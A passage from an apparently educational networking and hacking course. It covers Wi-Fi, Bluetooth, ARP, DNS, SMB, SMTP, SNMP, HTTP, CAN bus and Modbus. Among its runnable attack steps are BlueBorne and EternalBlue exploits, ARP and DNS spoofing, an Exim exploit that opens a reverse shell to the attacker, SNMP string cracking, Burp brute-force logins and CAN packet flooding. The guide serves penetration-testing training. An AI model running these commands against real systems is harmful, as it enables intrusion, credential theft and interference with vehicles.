| Probe Response | Management | `wlan.fc.type==0x05` |
| Beacon | Management | `wlan.fc.type==0x08` |
| Disassociation | Management | `wlan.fc.type==0x0A` |
| Authentication | Management | `wlan.fc.type==0x0B` |
| Deauthentication | Management | `wlan.fc.type==0x0C` |
| Data Frame | Data | `wlan.fc.type==0x20` |
| QoS Data | Data | `wlan.fc.type==0x28` |

---

## ⚡ Exercises

1. Use `iwconfig` to view all wireless connections.
2. Use `airmon-ng` to place your adapter into monitor mode.
3. Use `airodump-ng` to find all APs and clients in range.
4. Use Wireshark to filter only your Wi-Fi interface traffic.
5. Use `wash` to find any WPS-enabled devices in range.

---



---

# Chapter 6 — Bluetooth Networks


---

## Bluetooth Basics

- Developed in 1994 by **Ericsson Corp. (Sweden)**
- Named after 10th-century Danish King **Harald Bluetooth**
- Operates at **2.4–2.485 GHz** using **frequency hopping** at 1,600 hops/second (security measure)
- Minimum range: **10 meters**; many devices up to **100 meters**; extended with special antennas

### Discoverable Device Broadcasts
- Name
- Class
- List of services
- Technical information

### Pairing
When two devices pair, each exchanges a **pre-shared secret (link key)** stored for future pairing.  
Every device has a unique **48-bit identifier** (like a MAC address) and a manufacturer-assigned name.

### Piconet
- Bluetooth devices form a **piconet** — one master + up to **7 active slaves**
- Frequency hopping prevents interference between piconets

---

## Linux Bluetooth Tools (BlueZ)

BlueZ = Linux's Bluetooth protocol stack (installed by default on Kali).

```bash
# View Bluetooth interfaces (like ifconfig for BT)
hciconfig
hciconfig hci0 up        # Bring up interface

# Inquiry / scanning tool (device name, ID, class, clock)
hcitool scan             # Scan for nearby devices
hcitool inq              # Inquiry mode

# Sniff Bluetooth communication
hcidump
```

---

## Bluetooth Protocol Stack

```
┌─────────────────────────────┐
│  Adopted Protocols           │  PPP, UDP/TCP/IP, OBEX, WAP
├─────────────────────────────┤
│  Telephony Control           │  TCS Binary, AT-commands
├─────────────────────────────┤
│  Cable Replacement           │  RFCOMM
├─────────────────────────────┤
│  Bluetooth Core Protocols    │  Baseband, LMP, L2CAP, SDP
└─────────────────────────────┘
```

Applications typically use only one **vertical slice** of this stack.

---

## Bluetooth Security Modes

| Mode | Description |
|------|-------------|
| **Mode 1** | No active security |
| **Mode 2** | Service-level security — centralized security manager handles auth/config |
| **Mode 3** | Device-level security — authentication + encryption always on |

**Security mechanisms:**
- Frequency hopping algorithm (known only to paired devices)
- Pre-shared link key (128-bit encryption)

---

## Bluetooth Hacking Tools (Kali)

Go to: **Applications → Kali Linux → Wireless Attacks → Bluetooth Tools**

| Tool | Purpose |
|------|---------|
| **Bluelog** | Site survey — scan and log discoverable devices |
| **Bluemaho** | GUI suite for Bluetooth security testing |
| **Blueranger** | Locate devices using L2CAP pings, estimate distance |
| **Btscanner** | GUI scan for discoverable devices |
| **Redfang** | Find **hidden** Bluetooth devices |
| **Spooftooph** | Bluetooth spoofing tool |

---

## Bluetooth Attacks

| Attack | Description |
|--------|-------------|
| **Blueprinting** | Footprinting — enumerate device info |
| **Bluesnarfing** | Steal data (SMS, calendar, phonebook, images) from BT device |
| **Bluebugging** | Take full control of target's phone |
| **Bluejacking** | Send unsolicited "business card" messages |
| **Bluesmack** | Denial of Service against BT devices |

---

## BlueBourne Attack (CVE-2017-0785)

Released by **Armis Security**. Exploits SDP protocol — device only needs Bluetooth **ON** (not discoverable).  
Affected: iOS (not iOS 10+), Windows, Android.

```bash
# Install dependencies
sudo apt-get install bluetooth libbluetooth-dev
pip install pybluez
pip install pwntools

# Clone the exploit
git clone https://github.com/ojasookert/CVE-2017-0785
cd CVE-2017-0785
chmod 755 CVE-2017-0785.py

# Find target's MAC address
hcitool scan

# Run the exploit
python CVE-2017-0785.py TARGET=<MAC_ADDRESS>
```

The script exploits the SDP vulnerability to extract memory from the device.

---

## ⚡ Exercises

1. Install BlueZ if not already on your system.
2. Use `hciconfig` to find your Bluetooth adapter's MAC address.
3. Use `hcitool scan` to find nearby Bluetooth devices.

---



---

# Chapter 7 — Address Resolution Protocol (ARP)


---

## What is ARP?

**ARP (Address Resolution Protocol)** maps **logical IP addresses** to **physical MAC addresses** on a LAN.

- Operates at **Layers 2 and 3** of the OSI model
- Used by switches/routers to route traffic to the correct physical machine
- No authentication — critical security weakness

---

## How ARP Works

```
Computer 1 needs to send to Computer 2 (192.168.1.101)

1. Check ARP table → MAC for 192.168.1.101 found?
   YES → send directly to that MAC
   NO  → broadcast ARP request: "Who has 192.168.1.101?"

2. Computer 2 responds (unicast): "I have .101 — my MAC is 11:22:33:44:55:66"

3. Computer 1 updates ARP table → sends packet to 11:22:33:44:55:66
```

---

## ARP Commands

### Windows
```cmd
arp -a        # View ARP table (shows IP, MAC, type: static/dynamic)
```

### Linux
```bash
sudo arp -a   # View ARP table
sudo arp -v   # Verbose — shows flags mask and IP class
```

---

## ARP Packets in Wireshark

```wireshark
Filter: arp
```

Expand **Address Resolution Protocol** in Packet Details to see:
- Sender IP & MAC
- Target IP & MAC

---

## ARP for Reconnaissance

ARP has **no authentication** — attackers can send gratuitous ARP requests to discover all hosts on a LAN. Useful after compromising one machine and wanting to **pivot** to others (e.g. a database server).

### netdiscover
```bash
sudo netdiscover -h                         # Help

sudo netdiscover -r 192.168.100.0/24        # Scan subnet
```

Output shows: **IP address, MAC address, NIC vendor** for every host on the network.

---

## ARP Spoofing / MitM Attack

**How it works:**  
Attacker sends **gratuitous ARP replies** claiming *their* MAC = the gateway's IP.  
Victim updates ARP table → sends all traffic to attacker → **Man-in-the-Middle**.

```
Normal:   Victim ──────────────────► Gateway ──► Internet
MitM:     Victim ──► Attacker ──► Gateway ──► Internet
                      └── reads/alters traffic
```

### Tools for ARP MitM

```bash
# Ettercap (GUI + CLI)
ettercap -T -q -i eth0 -M arp /victim_IP/ /gateway_IP/

# arpspoof (dsniff suite)
arpspoof -i eth0 -t <victim_IP> <gateway_IP>

# driftnet — view victim's images in real-time
driftnet -i eth0
```

---

## ARP via Metasploit Meterpreter

After compromising a host, use ARP to pivot and discover other targets:

```bash
# In meterpreter session
run post/multi/gather/arp_scanner RHOSTS=192.168.1.0/24
```

Sends gratuitous ARP requests → discovers all hosts on the network → find valuable targets (file server, DB server).

---

## ⚡ Exercises

1. Use `arp -a` to view your ARP table.
2. Use `netdiscover` to find other hosts on your LAN.
3. Create a Wireshark filter to view only ARP packets.

---



---

# Chapter 8 — Domain Name Service (DNS)


---

## What is DNS?

DNS translates human-readable **domain names** → machine-readable **IP addresses**.

```
www.hackers-arise.com  →  23.236.62.147
```

Without DNS you'd have to memorize IP addresses of every website. DNS makes the internet usable.

---

## Domain Name Hierarchy

```
              . (root)
              │
         ┌────┴────┐
        .com      .org ...
         │
    ┌────┴────┐
  redhat    hackers-arise
    │
 ┌──┴──┐
sales  eng
```

- **TLD** = Top Level Domain (.com, .org, .edu)
- **SLD** = Second Level Domain (hackers-arise, redhat)
- **Subdomain** = left of SLD (sales.redhat, engineering.redhat)
- **FQDN** = Fully Qualified Domain Name = full path from root (www.hackers-arise.com.)

---

## The Hosts File

Before DNS, a single text file mapped names → IPs.  
Still present on every system — and **takes precedence over DNS queries**.

```bash
# Linux
sudo mousepad /etc/hosts      # Open hosts file
```

Example hosts file:
```
127.0.0.1        localhost
192.168.1.1      router.local
192.168.1.114    bankofamerica.com    # DNS spoofing via hosts file!
```

> 🎯 **Attack:** Add a line to `/etc/hosts` to redirect a domain to your malicious server. All local DNS queries for that domain will hit your IP instead.

---

## How DNS Works

```
Client asks: "What is download.beta.example.com?"

1. Client → Local DNS Server → "I don't know"
2. Local DNS → Root Server → "Try the .com TLD server at X.X.X.X"
3. Local DNS → .com TLD Server → "Try example.com authoritative server at Y.Y.Y.Y"
4. Local DNS → example.com Auth Server → "beta.example.com = Z.Z.Z.Z"
5. Local DNS → Client → "Z.Z.Z.Z"
6. Client caches result for future use
```

DNS is **distributed** and **hierarchical** — resistant to single-server failures.

---

## DNS Components

| Component | Description |
|-----------|-------------|
| **DNS Cache** | Previously resolved names stored locally (faster, no traffic) |
| **Resolvers** | Any client that needs to look up DNS (your computer) |
| **Name Servers** | Databases containing name→IP mappings |
| **Name Space** | The full database of IP addresses and names |

---

## DNS Record Types

| Record | Purpose | Example |
|--------|---------|---------|
| **A** | Domain → IPv4 address | `hackers-arise.com → 23.236.62.147` |
| **AAAA** | Domain → IPv6 address | |
| **CNAME** | Alias → another domain | `www → hackers-arise.com` |
| **MX** | Mail server for domain | Must point to domain, not IP |
| **NS** | Authoritative name server | |
| **PTR** | IP → hostname (reverse DNS) | |
| **SOA** | Start of Authority — first record in zone file | |
| **TXT** | Arbitrary text (SPF, DMARC, verification) | |

---

## DNS Uses UDP (not TCP)

- **Queries** use **UDP port 53** — fast, lightweight
- **Zone transfers** use **TCP port 53** — reliable for full DB sync

```bash
# Look up DNS records
dig hackers-arise.com
dig hackers-arise.com MX          # Mail records
dig hackers-arise.com NS          # Name server records
nslookup hackers-arise.com        # Alternative tool
```

---

## DNS Security & Vulnerabilities

### DNS Spoofing / Cache Poisoning
Inject false DNS records into a resolver's cache → redirect traffic to attacker's server.

```bash
# Tool: dnsspoof (intercept local DNS queries on LAN)
dnsspoof -i eth0 -f spoofhosts
```

### Zone Transfer Attack
If misconfigured, an attacker can download the **entire DNS zone** (all records).

```bash
# Attempt zone transfer
dig axfr @<dns-server> <domain>
```

### DoS Against DNS
DNS DoS = especially devastating because it makes the whole internet unusable (can't resolve anything).

### Iranian Hackers DNS Attack (2019)
Attackers used 3 techniques:
1. Changed DNS **A records** via managed DNS provider credentials
2. Changed DNS **NS records** via TLD provider credentials
3. Deployed an "attacker operations box" — internal queries → malicious server, external → real server

---

## DNSSec

**DNS Security Extensions** — adds digital signatures to DNS responses.

- Each DNS zone has a public/private key
- Resolvers use the public key to verify data authenticity
- Prevents zone transfer poisoning and data alteration

Without DNSSec: DNS is based on UDP (connectionless) — easily spoofed.

---

## Building a BIND DNS Server

BIND = Berkeley Internet Domain System — most widely used DNS server on the internet.

```bash
# Install
sudo apt-get install bind9
# or from source:
git clone https://gitlab.isc.org/isc-projects/bind9.git

# Configuration files at /etc/bind/
# named.conf.options  — global settings
# named.conf.local    — zone definitions

# Edit options
sudo leafpad /etc/bind/named.conf.options
# Set: listen-on port 53; allow-query; forwarders; recursion yes;

# Create forward zone file
cp /etc/bind/db.local /etc/bind/forward.yourdomain.local

# Create reverse zone file
cp /etc/bind/db.127 /etc/bind/reverse.yourdomain.local

# Restart service
sudo service bind9 restart
sudo systemctl restart bind9
```

---

## ⚡ Exercises

1. Open your hosts file with a text editor.
2. Build a BIND DNS server for your local domain.
3. Search the CVE database for recent DNS vulnerabilities.

---



---

# Chapter 9 — Server Message Block (SMB)


---

## What is SMB?

**SMB (Server Message Block)** — Application layer (Layer 7) protocol for:
- File sharing
- Printer sharing
- Named pipe sharing
- Port sharing

Client-server, request-response protocol. Enables users/apps to share resources across a LAN.  
**SMB over TCP/IP uses port 445.**

Originally developed by **IBM (1980s)**, adopted and extended by **Microsoft** for Windows.

```
Client ──── request ────► SMB Server
Client ◄─── response ─── SMB Server
(via TCP/IP or NetBIOS)
```

---

## CIFS vs SMB

| Term | Description |
|------|-------------|
| **SMB** | The protocol (current: SMB 2.0, 3.0) |
| **CIFS** | Common Internet File System — old Microsoft dialect of SMB (obsolete) |

- SMB 2.0 → introduced with Windows Vista (2006)
- SMB 3.0 → introduced with Windows 8 and Server 2012

---

## SMB Vulnerabilities

SMB has been the source of two of the **most critical Windows vulnerabilities** in history:

| Exploit | CVE | Impact |
|---------|-----|--------|
| **MS08-067** | CVE-2008-4250 | Remote code execution — Windows XP/Server 2003. Compromised millions. |
| **EternalBlue** | MS17-010 | NSA-developed exploit. Used by WannaCry and Petya ransomware. |

Both allow attackers to send **crafted packets to SMB** → **execute remote code with SYSTEM privileges**.

```bash
# Search Metasploit for SMB exploits
msf > search type:exploit smb

# Use EternalBlue
msf > use exploit/windows/smb/ms17_010_eternalblue
msf > set RHOSTS <target-IP>
msf > run
```

---

## Building a Samba Server (Linux SMB)

**Samba** = Linux/Unix implementation of SMB. Lets Linux share files with Windows systems.

```bash
# Install
sudo apt-get install samba

# Start service (daemon name is "smbd")
sudo service smbd start

# Configure — edit /etc/samba/smb.conf
sudo leafpad /etc/samba/smb.conf
```

Add to the end of `smb.conf`:
```ini
[HackersArise_share]
   comment = Samba on Hackers-Arise
   path = /home/OTW/HackersArise_share
   read only = no
   browsable = yes
```

```bash
# Create the shared directory
sudo mkdir /home/OTW/HackersArise_share

# Give all users access
sudo chmod 777 /home/OTW/HackersArise_share

# Restart to apply changes
sudo service smbd restart
```

Access from Windows:
```
\\192.168.1.101\HackersArise_share
```

---

## Metasploit SMB Search

```bash
msf > search type:exploit smb
```

Notable exploits in the list:
- `exploit/windows/smb/ms08_067_netapi` — MS08-067 (Windows XP/Server 2003)
- `exploit/windows/smb/ms17_010_eternalblue` — EternalBlue (Windows 7/Server 2008)
- Multiple Samba exploits for Linux

---

## ⚡ Exercises

1. Build a Samba server and share a directory on your LAN.

---



---

# Chapter 10 — SMTP (Simple Mail Transfer Protocol)


---

## What is SMTP?

**SMTP (Simple Mail Transfer Protocol)** — transfers email between users.  
First codified in 1983. Still the same core protocol today (with enhancements).

### Email Port Map

| Port | Protocol | Use |
|------|----------|-----|
| **25** | SMTP | Server-to-server (MTA ↔ MTA) |
| **587** | SMTP | Client submission (MUA → MSA) |
| **110** | POP3 | Download email from server |
| **143** | IMAP | Access email on server |

---

## Email Processing Model

```
[Sender: Ana]                                    [Receiver: Lav]
    │                                                  │
   MUA (Outlook/Thunderbird)                      MUA (reads email)
    │ SMTP port 587                                    │
   MSA/MTA (mail server)                         MDA (local delivery)
    │ SMTP port 25                                     │
    └──────────────────────────────────────────► MTA (target mail server)
                   (MTA uses DNS MX lookup to find target)
```

**Key agents:**
| Agent | Name | Role |
|-------|------|------|
| **MUA** | Mail User Agent | Email client (Outlook, Thunderbird) |
| **MSA** | Mail Submission Agent | Accepts email from MUA |
| **MTA** | Mail Transfer Agent | Routes email between servers |
| **MDA** | Mail Delivery Agent | Delivers to local recipient mailbox |

**Popular Linux MTAs:** sendmail, EXIM, postfix  
**Windows:** Microsoft Exchange Server

---

## SMTP Communication Flow (Wireshark)

```
Packet 1-3:  TCP 3-way handshake (client → SMTP server)
Packet 4:    Server identifies itself + SMTP banner
Packet 5:    Client sends EHLO (initiate SMTP session)
Packet 8:    Client identifies sender (MAIL FROM)
Packet 10:   Client identifies receiver (RCPT TO)
...          DATA → message content → . (end)
```

---

## Building an SMTP Server (Exim4)

```bash
# Install exim4
sudo apt install exim4

# Run configuration wizard
sudo dpkg-reconfigure exim4-config
```

Wizard questions:
1. Mail server type → "internet site" (send/receive across internet)
2. Domain name → your domain (e.g. hackers-arise.com)
3. IP to listen on → your server IP
4. Local recipient domains → leave as default
5. Relay domains → leave blank
6. Local mail delivery → mbox or home directory
7. Minimize DNS lookups → YES
8. Relay domains → leave blank
9. Split config file → NO (unsplit = more stable)

```bash
# Start exim4
sudo service exim4 start
```

---

## SMTP Reconnaissance

```bash
# Scan SMTP port with service detection
nmap -sT -A 192.168.56.103 -p25

# Run all SMTP nmap scripts (user enumeration, vuln scan)
nmap --script=smtp-* 192.168.56.103 -p 25
```

Output may show:
- **Users enumerated** (for social engineering)
- **CVE vulnerabilities** (e.g. CVE-2010-4344 for exim4)

---

## Exploiting SMTP with Metasploit

```bash
# Launch Metasploit
msfconsole

# Search for exim exploits
msf5 > search type:exploits exim

# Use the exim4 string format exploit
msf5 > use exploit/unix/smtp/exim4_string_format

# Get exploit info
msf5 > info

# Set target
msf5 > set RHOSTS 192.168.56.103

# Set payload (reverse Perl shell)
msf5 > set PAYLOAD cmd/unix/reverse_perl

# Set callback port (443 = HTTPS port, often allowed through firewalls)
msf5 > set LPORT 443
msf5 > set LHOST <your-IP>

# Fire!
msf5 > exploit
```

If successful → you get a shell session. Verify with Linux commands:
```bash
id         # Should show uid=0 (root)
whoami     # root
pwd        # /var/spool/exim4
uname -a   # System info
```

> **Note:** Linux shells from Metasploit have NO prompt — just an empty line. Type commands anyway.

---

## Notable SMTP Vulnerabilities

| Year | Target | Impact |
|------|--------|--------|
| 2021 | Microsoft Exchange Server | Chinese hackers accessed large corps' email (FBI authorized to patch US systems) |
| 2020 | Exim mail servers | Two severe vulns allowing unauthorized email access |

---

## ⚡ Exercises

1. Build an SMTP server (Exim4) for your domain.
2. Run `nmap --script=smtp-*` against your new server and review the output.

---



---

# Chapter 11 — SNMP (Simple Network Management Protocol)


---

## What is SNMP?

**SNMP** manages and monitors network devices (routers, switches, printers, servers).  
If an attacker gains access to SNMP, they can:
- **Harvest** vast information about every device on the network
- **Disable or reconfigure** routers and switches
- **Unmask encrypted VPN communications** (NSA ExtraBacon exploit)

**Uses UDP ports 161 and 162.**

---

## SNMP Architecture

```
           SNMP Manager (admin computer)
               │  UDP 161/162
    ┌──────────┼──────────┐
    ▼          ▼          ▼
 [Router]  [Switch]  [Server]   ← each runs an SNMP Agent
    └──────────┴──────────┘
              MIB
   (Management Information Base)
   Contains: users, software, OS, open ports, configs...
```

The **MIB** = hierarchical database holding everything about every managed device.

---

## SNMP Versions

| Version | Security | Notes |
|---------|----------|-------|
| **SNMPv1** | Very poor | Cleartext. Default community strings: `public` (read) / `private` (write). Still widely used. |
| **SNMPv2** | Slightly better | Not backward-compatible → not widely adopted |
| **SNMPv3** | Strong | Encryption + integrity + auth. Not yet universal |

> ⚠️ Even if strings are changed, **SNMPv1 is cleartext** — sniff the wire to grab them.

---

## SNMP PDU Types

| PDU | Purpose |
|-----|---------|
| GetRequest | Request info from agent |
| SetRequest | Set a value on agent |
| GetNextRequest | Walk through MIB |
| GetBulkRequest | Get large chunks |
| Response | Agent reply |
| Trap | Unsolicited agent alert |
| InformRequest | Manager to manager |

---

## Abusing SNMP — snmpcheck

```bash
# Dump MIB info (default: public string, SNMPv1)
snmpcheck -t <target-IP>

# Custom community string
snmpcheck -t <target-IP> -c <community-string>
```

**Output includes:**
- Hardware info
- OS + uptime *(check if patched)*
- Storage info
- **User accounts** *(use for password attacks)*
- **Software installed** *(find exploitable versions)*

---

## Cracking SNMP Community Strings — onesixtyone

```bash
# View built-in dictionary
cat /usr/share/doc/onesixtyone/dict.txt

# Crack community string
onesixtyone 192.168.1.102 -c /usr/share/doc/onesixtyone/dict.txt
```

If found, use the cracked strings with `snmpcheck` to pull the full MIB.

> 💡 **Tip:** Add company-name variations to your wordlist — lazy admins often use company-related strings.

---

## NSA ExtraBacon

Snowden documents confirmed NSA exploited SNMP to unmask encrypted **Cisco VPN** traffic. Patched by Cisco, but the NSA likely has further SNMP-based exploits.

---

## Quick Reference

```bash
snmpcheck -t <IP>                          # Dump MIB
onesixtyone <IP> -c dict.txt               # Crack community string
nmap -sU -p 161 <IP>                       # Check SNMP port
nmap -sU -p 161 --script=snmp-info <IP>    # SNMP info via nmap
```

---



---

# Chapter 12 — HTTP


---

## HTTP Protocol

**HyperText Transfer Protocol** — core communication protocol of the web.  
Message-based: client sends **request**, server sends **response**. Connection-less but uses TCP.

---

## HTTP Request Structure

```
GET /index.html HTTP/1.1          ← Method + URL + Version
Host: www.example.com             ← Headers
User-Agent: Mozilla/5.0
Accept: text/html
                                  ← Blank line
                                  ← Optional body
```

**First line elements:**
1. **Method** (GET, POST, etc.)
2. **URL**
3. **HTTP version**

---

## HTTP Methods

| Method | Purpose |
|--------|---------|
| **GET** | Retrieve a resource |
| **POST** | Submit data / perform actions |
| **HEAD** | Like GET but no body returned |
| **PUT** | Upload a resource |
| **OPTIONS** | Ask server what methods are available |
| **TRACE** | Diagnostic — echoes request back |

---

## HTTP Status Codes

| Code | Category | Common Examples |
|------|----------|-----------------|
| 1xx | Informational | 100 Continue |
| 2xx | Success | 200 OK, 201 Created |
| 3xx | Redirect | 301 Moved Permanently, 302 Found, 304 Not Modified |
| 4xx | Client Error | 400 Bad Request, 401 Unauthorized, 403 Forbidden, 404 Not Found |
| 5xx | Server Error | 500 Internal Server Error, 503 Service Unavailable |

---

## HTTP Headers (Key Ones)

### Request Headers
| Header | Purpose |
|--------|---------|
| `Host` | Target hostname |
| `User-Agent` | Browser/client identifier |
| `Cookie` | Submits stored cookies |
| `Authorization` | Submits credentials |
| `Referer` | URL of referring page |
| `Accept` | Content types accepted |

### Response Headers
| Header | Purpose |
|--------|---------|
| `Set-Cookie` | Issues cookie to client |
| `Server` | Web server software (e.g. Apache, nginx) |
| `Location` | Redirect target (3xx responses) |
| `WWW-Authenticate` | Auth type supported |
| `Content-Type` | MIME type of body |
| `X-Frame-Options` | Clickjacking protection |

---

## Cookies

- Server issues via `Set-Cookie` response header
- Client stores and sends back on future requests
- Used to maintain session state (e.g. logged-in status)
- Name/value pairs, no spaces

```
Set-Cookie: Tracking=wdr66gyU34pli89
Cookie: Tracking=wdr66gyU34pli89      ← client sends back next request
```

> 🎯 **Attack:** Steal cookies → impersonate user (**session hijacking**). Use Wireshark or BurpSuite to intercept.

---

## URL Structure

```
protocol://hostname[:port]/[/path/]file[?param=value]

https://www.hackers-arise.com:443/login?user=admin
  │          │                │    │        │
  protocol   hostname         port path     parameter
```

Port is optional — only needed if different from default (http=80, https=443).

---

## HTTPS

HTTP tunneled over **SSL/TLS** → encrypted → protects confidentiality and integrity.  
Without HTTPS, traffic is cleartext → vulnerable to **MitM** interception.

---

## HTTP Authentication Types

| Type | Method |
|------|--------|
| **Basic** | Base64-encoded credentials in header (NOT encrypted — easily decoded) |
| **NTLM** | Challenge-response mechanism |
| **Digest** | Challenge-response using MD5 + nonce |

---

## HTTP Proxies

A proxy sits between client browser and web server:
```
Browser → Proxy → Internet → Web Server
Browser ← Proxy ← Internet ← Web Server
```
Used for: access control, caching, authentication, content filtering.  
**BurpSuite** acts as an intercepting proxy for web app hacking.

---

## Hacking Web App Authentication — BurpSuite

### Setup
1. Launch BurpSuite (built into Kali): `burpsuite &`
2. Create Temporary Project → Use Burp Defaults → Start Burp
3. Enable **Proxy → Intercept**
4. In Firefox: Preferences → Network → Manual proxy → `127.0.0.1:8080`

### Attack 1 — Sniper (Known Username)

```
Target: Crack the password for a known username

1. Browse to login page (e.g. DVWA)
2. Enter any username + password → BurpSuite intercepts request
3. Right-click → Send to Intruder
4. Positions tab → Clear → highlight password field → Add
5. Attack type: Sniper
6. Payloads tab → add password list (top10000passwords.txt)
7. Start Attack
8. Look for a response with different Status or Length → successful login!
```

### Attack 2 — Cluster Bomb (Unknown Username & Password)

```
Target: Crack both username AND password

1. Same setup, but highlight BOTH username and password fields
2. Attack type: Cluster Bomb
3. Payload Set 1: username wordlist
4. Payload Set 2: password wordlist + enable Character Substitution
   (a=4, b=8, e=3 etc. — common "l33t speak" substitutions)
5. Start Attack → looks through all combinations
6. ~2 billion attempts — look for Status 200 or different Length
```

**Character substitution** munges passwords to handle common letter-number substitutions users make.

**Reading results:** All failed attempts = same Status code (302) + same Length. Successful login = **different** Status (200) or **different** Length.

---

## ⚡ Quick Reference

```
HTTP ports:  80 (HTTP)  443 (HTTPS)
Proxy:       127.0.0.1:8080 (BurpSuite default)
DVWA:        Deliberately Vulnerable Web App (practice target)
OWASP BWA:  OWASP Broken Web Apps VM (practice target)
```

---



---

# Chapter 13 — Automobile Networks (CAN Bus)


---

## The CAN Protocol

**CAN (Controller Area Network)** — the dominant protocol for in-vehicle communication between microcontrollers, sensors, gauges, actuators.

- Developed by **Robert Bosch GmbH** (Germany), released at SAE meeting **1986**
- Standardized as **ISO 11898-1** and **ISO 11898-2**
- Designed for robust communication **without a host computer**
- Operates like a **broadcast network** — every node sees every message
- Runs over **two wires**: CAN High and CAN Low (differential signaling)
- **No security** — no encryption, no authentication

---

## CAN Message Types

| Type | Purpose |
|------|---------|
| **Data Frame** | Only frame used for actual data transmission |
| **Remote Frame** | Destination node requests data from source |
| **Error Frame** | Signals an error on the bus |
| **Overload Frame** | Signals internal overload condition |

---

## CAN Packet Structure (Standard)

```
┌──────────────┬───────────┬──────────────────┬───────────┐
│ Arbitration  │ Identifier│ Data Length Code │   Data    │
│     ID       │ Extension │   (DLC: 0-8B)   │ (up to 8B)│
└──────────────┴───────────┴──────────────────┴───────────┘
```

- **Arbitration ID** — ID of the sending device
- **No source address** in packet — spoofing is trivial
- Extended CAN packets: same structure but chained for longer IDs (backward compatible)

---

## Security Issues

- **No encryption** → MitM attacks possible
- **No authentication** → anyone can spoof messages
- **Broadcast** → every node sees every packet
- Some manufacturers added auth for mission-critical systems (brakes, software updates) but not all

---

## OBD-II Connector

Every modern car has an **OBD-II port** (under the dashboard) — 16 pins.  
Mechanics connect computers here to read diagnostic data.  
Hackers can too — connect here to send messages on the CAN bus.

---

## can-utils (SocketCAN)

Linux tools for communicating with CAN networks. Contributed by **Volkswagen Research** to the Linux kernel.

```bash
# Install
sudo apt install can-utils
# or
git clone https://github.com/linux-can/can-utils
```

### Key Tools

| Tool | Purpose |
|------|---------|
| `candump` | Display, filter, log CAN traffic |
| `canplayer` | Replay CAN log files |
| `cansend` | Send a single CAN frame |
| `cangen` | Generate random CAN traffic |
| `cansniffer` | Display CAN data differences |
| `canlogserver` | Log CAN frames from remote/local host |

---

## Setting Up a Virtual CAN Network

```bash
# Load vcan kernel module
sudo modprobe vcan

# Create virtual interface
sudo ip link add dev can0 type vcan
sudo ip link set up vcan0

# Verify
ifconfig vcan0
```

---

## ICSim — CAN Simulator

CAN-Bus simulator by **Craig Smith** (author of *The Car Hackers Handbook*).

```bash
# Install dependencies
sudo apt-get install libsdl2-dev libsdl2-image-dev -y

# Download ICSim
git clone https://github.com/zombieCraig/ICSim
cd ICSim

# Set up virtual CAN
./setup_vcan.sh

# Start the instrument panel (speedometer, doors, signals)
./icsim vcan0

# Start the controller
./controls vcan0
```

---

## Sniffing CAN Traffic

```bash
# Colorized live CAN traffic
cansniffer -c vcan0

# Filter for a specific Arbitration ID
cansniffer -c vcan0
# then type:
-000000    # (masks everything)
+161       # (show only ID 161)

# Capture and log to file
candump -c -l vcan0

# Capture + view + ASCII output simultaneously
candump -c -l -s 0 -a vcan0
```

---

## Replaying CAN Traffic

```bash
# Replay a captured log file
canplayer -I candump-XXXXXXXXXX.log
```

---

## Sending Custom CAN Frames — cansend

```bash
# Format: cansend <interface> <ArbitrationID>#<data>
cansend vcan0 161#000005500108000d
```

---

## Reverse Engineering — Accelerate the Car

**Goal:** Find which CAN packet accelerates the vehicle to 100 mph.

```bash
# Step 1: Start sniffer
cansniffer -c vcan0

# Step 2: Press UP arrow in controller → accelerate to 100mph
# Watch for rapidly changing values (shown in red) → likely candidates

# Step 3: Filter for suspected ID
-000000
+244

# Step 4: Record the values at 100mph

# Step 5: Replay that packet
cansend vcan0 244#0000003812

# Step 6: If single packet isn't enough (normal CAN packets override it),
# flood with continuous packets
while true; do cansend vcan0 244#0000003812; done
# Car accelerates to 100mph — ghost in the machine!
```

---

## Key Fob Hacking — SARA

**PKES (Passive Keyless Entry and Start)** — proximity unlocking/starting. Introduced 1999.

**SARA = Signal Amplification Relay Attack**

```
Normal:  Key fob (LF signal) ──────────────► Car (nearby, ~10cm)

Attack:  Key fob ──► Emitter ──(amplified RF)──► Receiver ──► Car
         (fob is inside house)                   (near car)
```

- Signal is relayed (amplified) across distance → car thinks fob is nearby → unlocks
- No need to decrypt — just relay the encrypted signal (like pass-the-hash)
- Works on most cars before 2014, Honda cars up to 2021

**Required hardware:** 2 RF transceivers (emitter + receiver) operating at ~2.5GHz

---

## ⚡ Exercises

1. Download can-utils.
2. Download ICSim.
3. Create a virtual CAN network (`vcan0`).
4. Replicate the CAN replay attack from this chapter.

---



---

# Chapter 14 — SCADA/ICS Networks


---

## What is SCADA/ICS?

**SCADA** = Supervisory Control and Data Acquisition  
**ICS** = Industrial Control Systems  

Controls **physical infrastructure**: petroleum refineries, manufacturing, water/sewage plants, electric grid, pipelines.

Key difference from IT systems: **many proprietary protocols**, not just TCP/IP.

---

## Major SCADA Manufacturers

- Siemens
- Honeywell
- Toshiba
- Rockwell Automation / Allen-Bradley
- Mitsubishi
- GE
- Schneider Electric

Each uses varied (sometimes proprietary) protocols — **security through obscurity** has historically protected them. That era is ending.

---

## SCADA Communication Protocols

| Protocol | Notes |
|----------|-------|
| **Modbus** | Most widely used. Original from 1979. |
| DNP3 | Utility/energy sector |
| ICCP | Inter-control center comms |
| CIP / EtherNet/IP | Rockwell/Allen-Bradley |
| CompoNet / ControlNet / DeviceNet | Industrial networks |
| OPC | OLE for Process Control |
| PROFIBUS | Process Field Bus |
| Foundation Fieldbus H1 | Process automation |

---

## Modbus — The Most Important Protocol

### Modbus RTU (Serial)
- Developed **1979** by Modicon (now Schneider Electric)
- Operates at **OSI Layer 7**
- Lightweight, simple, request/reply model
- **Data limit: 253 bytes**
- Up to **32 devices** on a serial link, each with unique ID
- **Master/Slave** architecture — only master initiates queries

```
Master → query (slave ID, function code, data, checksum) → Slave
Master ← response ← Slave
```

### Modbus TCP
- Modbus protocol **encapsulated in TCP/IP**
- Same function codes + request/reply
- **Port 502**
- Adds 7-byte MBAP header (2 header + 2 protocol ID + 2 length + 1 unit ID)
- Removes CRC checksum (TCP handles integrity)

---

## Modbus Function Codes

| Code | Function |
|------|----------|
| 01 | Read Coil Status |
| 02 | Read Input Status |
| 03 | Read Holding Registers |
| 04 | Read Input Registers |
| 05 | Force Single Coil |
| 06 | Preset Single Register |
| 08 | Diagnostics |
| 15 | Force Multiple Coils |
| 16 | Preset Multiple Registers |

**Function Code 8 — Diagnostics:**  
Sub-function **04 = Force Listen Only Mode** → can create a **DoS** on Modbus devices.

---

## Modbus Security Problems

| Issue | Impact |
|-------|--------|
| **No authentication** | Anyone with a valid packet can control devices |
| **No encryption** | All traffic in cleartext — sniffable |
